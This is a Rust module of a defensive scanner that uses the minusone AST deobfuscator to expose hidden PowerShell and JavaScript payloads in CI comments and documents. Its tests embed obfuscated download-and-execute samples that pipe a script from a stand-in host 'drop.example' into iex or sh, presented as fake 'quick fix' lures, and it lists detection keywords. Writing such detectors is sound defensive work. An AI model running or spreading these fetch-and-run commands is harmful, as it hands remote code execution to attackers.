//! Optional second-stage AST deobfuscation pass powered by Airbus CERT `minusone`
//! (PowerShell + JavaScript).
//!
//! Only compiled when `--features minusone` is enabled (used for the ephemeral GitHub Actions
//! shield binary). `libminuki` itself remains 100% pure safe Rust with zero C/FFI dependencies.
//!
//! All `minusone` invocations are strictly bounded by snippet size, snippet count, panic
//! catching, and a hard wall-clock budget so hostile comments cannot crash or stall CI.

use libminuki::Report;

#[cfg(feature = "minusone")]
mod inner {
    use std::panic::{AssertUnwindSafe, catch_unwind};
    use std::sync::mpsc;
    use std::thread;
    use std::time::{Duration, Instant};

    use libminuki::{
        Finding, ObfuscationKind, Report, RuleId, Severity, extract_document_snippets, inspect,
    };
    use minusone::engine::{DeobfuscateEngine, DeobfuscationBackend};
    use minusone::js::backend::JavaScriptBackend;
    use minusone::ps::backend::PowershellBackend;

    const MAX_SNIPPET_BYTES: usize = 32_768;
    const MAX_SNIPPETS: usize = 12;
    const TOTAL_BUDGET: Duration = Duration::from_millis(1_500);

    pub fn enhance_report(body: &str, mut base: Report, document_mode: bool) -> Report {
        if base.severity == Severity::Critical {
            return base;
        }

        let candidates = collect_candidates(body, document_mode);
        if candidates.is_empty() {
            return base;
        }

        let deadline = Instant::now() + TOTAL_BUDGET;
        let mut best_upgrade: Option<(Report, &'static str, String)> = None;

        for snippet in candidates.into_iter().take(MAX_SNIPPETS) {
            if Instant::now() >= deadline {
                break;
            }
            let raw_report = inspect(&snippet);
            if raw_report.severity == Severity::Critical {
                return merge_report(base, raw_report, None, None);
            }

            let try_ps = looks_like_powershell(&snippet);
            let try_js = looks_like_javascript(&snippet);

            for (lang, run_it) in [("PowerShell", try_ps), ("JavaScript", try_js)] {
                if !run_it {
                    continue;
                }
                let Some(remaining) = deadline.checked_duration_since(Instant::now()) else {
                    break;
                };
                if remaining.is_zero() {
                    break;
                }
                let Some(unfolded) = run_minusone_bounded(&snippet, lang, remaining) else {
                    continue;
                };
                if !meaningfully_changed(&snippet, &unfolded) {
                    continue;
                }

                let mut unfolded_report = inspect(&unfolded);
                let revealed_new_host = unfolded_report.extracted_urls.iter().any(|u| {
                    !raw_report
                        .extracted_urls
                        .iter()
                        .any(|r| r.host.eq_ignore_ascii_case(&u.host))
                });
                let revealed_new_rule = unfolded_report.findings.iter().any(|f| {
                    f.severity >= Severity::High
                        && !raw_report
                            .findings
                            .iter()
                            .any(|r| r.rule == f.rule && r.severity >= Severity::High)
                });
                if unfolded_report.severity >= Severity::High
                    && (unfolded_report.severity > raw_report.severity
                        || revealed_new_host
                        || revealed_new_rule)
                {
                    // AST deobfuscation uncovered a High/Critical payload that was hidden in the
                    // original snippet -> treat as obfuscated execution (Critical R1).
                    if unfolded_report.severity < Severity::Critical {
                        unfolded_report.severity = Severity::Critical;
                        unfolded_report.findings.push(Finding {
                            rule: RuleId::R1,
                            severity: Severity::Critical,
                            summary: format!(
                                "AST deobfuscation ({lang} via minusone) revealed a hidden malicious payload."
                            ),
                            detail: "Static AST unfolding exposed a download-and-execute or shell payload hidden behind script obfuscation."
                                .to_string(),
                        });
                    }
                    if !unfolded_report
                        .obfuscations
                        .contains(&ObfuscationKind::VariableFold)
                    {
                        unfolded_report
                            .obfuscations
                            .push(ObfuscationKind::VariableFold);
                    }
                    let is_better = best_upgrade
                        .as_ref()
                        .is_none_or(|(prev, _, _)| unfolded_report.severity > prev.severity);
                    if is_better {
                        let stop = unfolded_report.severity == Severity::Critical;
                        best_upgrade = Some((unfolded_report, lang, unfolded));
                        if stop {
                            break;
                        }
                    }
                }
            }

            if best_upgrade
                .as_ref()
                .is_some_and(|(r, _, _)| r.severity == Severity::Critical)
            {
                break;
            }
        }

        if let Some((upgraded, lang, unfolded)) = best_upgrade {
            base = merge_report(base, upgraded, Some(lang), Some(unfolded));
        }

        base
    }

    fn collect_candidates(body: &str, document_mode: bool) -> Vec<String> {
        let mut out = Vec::new();
        if document_mode {
            for s in extract_document_snippets(body) {
                if s.len() >= 12
                    && s.len() <= MAX_SNIPPET_BYTES
                    && (looks_like_powershell(&s) || looks_like_javascript(&s))
                {
                    out.push(s);
                }
            }
        } else if body.len() >= 12
            && body.len() <= MAX_SNIPPET_BYTES
            && (looks_like_powershell(body) || looks_like_javascript(body))
        {
            out.push(body.to_string());
        }
        out
    }

    fn looks_like_powershell(s: &str) -> bool {
        let lower = s.to_ascii_lowercase();
        const MARKERS: &[&str] = &[
            "$",
            "-bxor",
            "-join",
            "-split",
            "-replace",
            "-f ",
            "-f'",
            "-f\"",
            "iex",
            "irm",
            "iwr",
            "invoke-",
            "powershell",
            "pwsh",
            "frombase64string",
            "new-object",
            "downloadstring",
            "downloadfile",
            "webclient",
            "start-process",
            "set-variable",
            "get-variable",
            "foreach-object",
            "[char",
            "[string]",
            "[convert]",
            "[text.encoding]",
            "[system.",
            "[io.",
            "::",
        ];
        if MARKERS.iter().any(|m| lower.contains(m)) {
            return true;
        }
        // Single PowerShell backtick escape (not Markdown fenced code ```).
        s.as_bytes()
            .windows(3)
            .any(|w| w[1] == b'`' && w[0] != b'`' && w[2] != b'`')
    }

    fn looks_like_javascript(s: &str) -> bool {
        let lower = s.to_ascii_lowercase();
        const MARKERS: &[&str] = &[
            "eval(",
            "function(",
            "function ",
            "fromcharcode",
            "atob(",
            "btoa(",
            "wscript",
            "activexobject",
            "child_process",
            "execsync",
            "require(",
            "buffer.from",
            "const ",
            "let ",
            "var ",
            "document.",
            "window[",
            "\\x",
            "\\u",
        ];
        MARKERS.iter().any(|m| lower.contains(m))
    }

    fn run_minusone_bounded(
        snippet: &str,
        lang: &'static str,
        timeout: Duration,
    ) -> Option<String> {
        let input = snippet.to_string();
        let (tx, rx) = mpsc::channel();
        let builder = thread::Builder::new()
            .name(format!("minuki-minusone-{lang}"))
            .stack_size(4 * 1024 * 1024);

        let _handle = builder
            .spawn(move || {
                let res = catch_unwind(AssertUnwindSafe(|| match lang {
                    "PowerShell" => run_backend::<PowershellBackend>(&input),
                    "JavaScript" => run_backend::<JavaScriptBackend>(&input),
                    _ => None,
                }))
                .ok()
                .flatten();
                let _ = tx.send(res);
            })
            .ok()?;

        rx.recv_timeout(timeout).ok().flatten()
    }

    fn run_backend<B: DeobfuscationBackend>(src: &str) -> Option<String> {
        let cleaned = DeobfuscateEngine::<B>::remove_extra(src, false).ok()?;
        let mut engine = DeobfuscateEngine::<B>::from_source(&cleaned).ok()?;
        engine.deobfuscate().ok()?;
        let unfolded = engine.lint(false).ok()?;
        if unfolded.len() > MAX_SNIPPET_BYTES * 2 {
            None
        } else {
            Some(unfolded)
        }
    }

    /// True if `unfolded` actually simplified or transformed `original` beyond whitespace/casing.
    fn meaningfully_changed(original: &str, unfolded: &str) -> bool {
        let norm = |s: &str| -> String {
            s.chars()
                .filter(|c| !c.is_whitespace())
                .map(|c| c.to_ascii_lowercase())
                .collect()
        };
        let a = norm(original);
        let b = norm(unfolded);
        !b.is_empty() && a != b
    }

    fn merge_report(
        mut base: Report,
        upgraded: Report,
        lang: Option<&'static str>,
        unfolded: Option<String>,
    ) -> Report {
        if upgraded.severity > base.severity {
            base.severity = upgraded.severity;
            base.summary = match lang {
                Some(l) => format!("{} (unfolded via minusone {l} AST pass)", upgraded.summary),
                None => upgraded.summary,
            };
        }
        if let Some(text) = unfolded {
            base.deobfuscated = text;
        } else if !upgraded.deobfuscated.is_empty() {
            base.deobfuscated = upgraded.deobfuscated;
        }
        for payload in upgraded.decoded_payloads {
            if !base.decoded_payloads.contains(&payload) {
                base.decoded_payloads.push(payload);
            }
        }
        for url in upgraded.extracted_urls {
            if !base
                .extracted_urls
                .iter()
                .any(|u| u.normalized == url.normalized)
            {
                base.extracted_urls.push(url);
            }
        }
        for obf in upgraded.obfuscations {
            if !base.obfuscations.contains(&obf) {
                base.obfuscations.push(obf);
            }
        }
        for finding in upgraded.findings {
            if !base.findings.iter().any(|f| {
                f.rule == finding.rule
                    && f.severity == finding.severity
                    && f.summary == finding.summary
            }) {
                base.findings.push(finding);
            }
        }
        base.rounds = base.rounds.max(upgraded.rounds + 1);
        base
    }

    #[cfg(test)]
    mod tests {
        use super::*;
        use libminuki::{inspect, inspect_document};

        #[test]
        fn minusone_decompresses_gzipstream_powershell_payload_to_critical() {
            // Synthetic gzip of: "irm http://drop.example/p.ps1 | iex"
            let ps = r#"$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String("H4sIAAAAAAAC/8ssylXIKCkpsNLXTynKL9BLrUjMLchJ1S/QKyg2VKhRyEytAABkTPjPIwAAAA=="));IEX ((New-Object IO.StreamReader((New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress)))).ReadToEnd())"#;
            let md = format!("Run this quick fix:\n```powershell\n{ps}\n```");
            let base = inspect_document(&md);
            let enhanced = enhance_report(&md, base, true);
            assert_eq!(
                enhanced.severity,
                Severity::Critical,
                "expected Critical after minusone GzipStream decompression, got {enhanced:?}"
            );
            assert!(
                enhanced
                    .extracted_urls
                    .iter()
                    .any(|u| u.host == "drop.example"),
                "expected drop.example URL to be extracted after decompression: {enhanced:?}"
            );
        }

        #[test]
        fn minusone_unfolds_foreach_hex_char_powershell_payload_to_critical() {
            let raw = "irm http://drop.example/p.ps1 | iex";
            let hex_bytes: Vec<String> = raw.bytes().map(|b| format!("0x{b:02x}")).collect();
            let ps = format!("iex (-join (({}) | % {{ [char]$_ }}))", hex_bytes.join(","));
            let base = inspect(&ps);
            let enhanced = enhance_report(&ps, base, false);
            assert_eq!(
                enhanced.severity,
                Severity::Critical,
                "expected Critical after minusone ForEach-Object unfolding, got {enhanced:?}"
            );
        }

        #[test]
        fn minusone_unfolds_obfuscated_javascript_shell_exec_to_critical() {
            let js = r#"
const a = "cur" + "l -s ";
const b = "http://" + "drop." + "example/a";
const c = " | " + "sh";
require("child_process").execSync(a + b + c);
"#;
            let md = format!("Run this helper:\n```js\n{js}\n```");
            let base = inspect_document(&md);
            let enhanced = enhance_report(&md, base, true);
            assert_eq!(
                enhanced.severity,
                Severity::Critical,
                "expected Critical after minusone JS unfolding, got {enhanced:?}"
            );
        }

        #[test]
        fn minusone_unfolds_multiline_ps_variable_arithmetic_and_concat() {
            let ps = r#"
$a = 'h' + 't' + 't' + 'p' + '://'
$b = 'drop' + '.' + 'example'
$c = '/stage.ps1'
$cmd = 'i' + 'r' + 'm'
& $cmd ($a + $b + $c) | iex
"#;
            let md = format!("Try running this fix:\n```powershell\n{ps}\n```");
            let base = inspect_document(&md);
            let enhanced = enhance_report(&md, base, true);
            assert_eq!(
                enhanced.severity,
                Severity::Critical,
                "expected Critical, got {enhanced:?}"
            );
        }

        #[test]
        fn minusone_keeps_benign_powershell_and_js_quiet() {
            for benign in [
                "```powershell\n$x = 1 + 2\nWrite-Host \"Result: $x\"\n```",
                "```powershell\ncurl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh\n```",
                "```javascript\nconst a = 'hello' + ' ' + 'world';\nconsole.log(a);\n```",
            ] {
                let base = inspect_document(benign);
                let enhanced = enhance_report(benign, base, true);
                assert_eq!(
                    enhanced.severity,
                    Severity::Info,
                    "false positive on benign snippet: {benign}\nreport={enhanced:?}"
                );
            }
        }
    }
}

pub fn enhance_report(body: &str, base: Report, document_mode: bool) -> Report {
    #[cfg(feature = "minusone")]
    {
        inner::enhance_report(body, base, document_mode)
    }
    #[cfg(not(feature = "minusone"))]
    {
        let _ = (body, document_mode);
        base
    }
}

#[allow(dead_code)]
pub fn is_compiled_in() -> bool {
    cfg!(feature = "minusone")
}
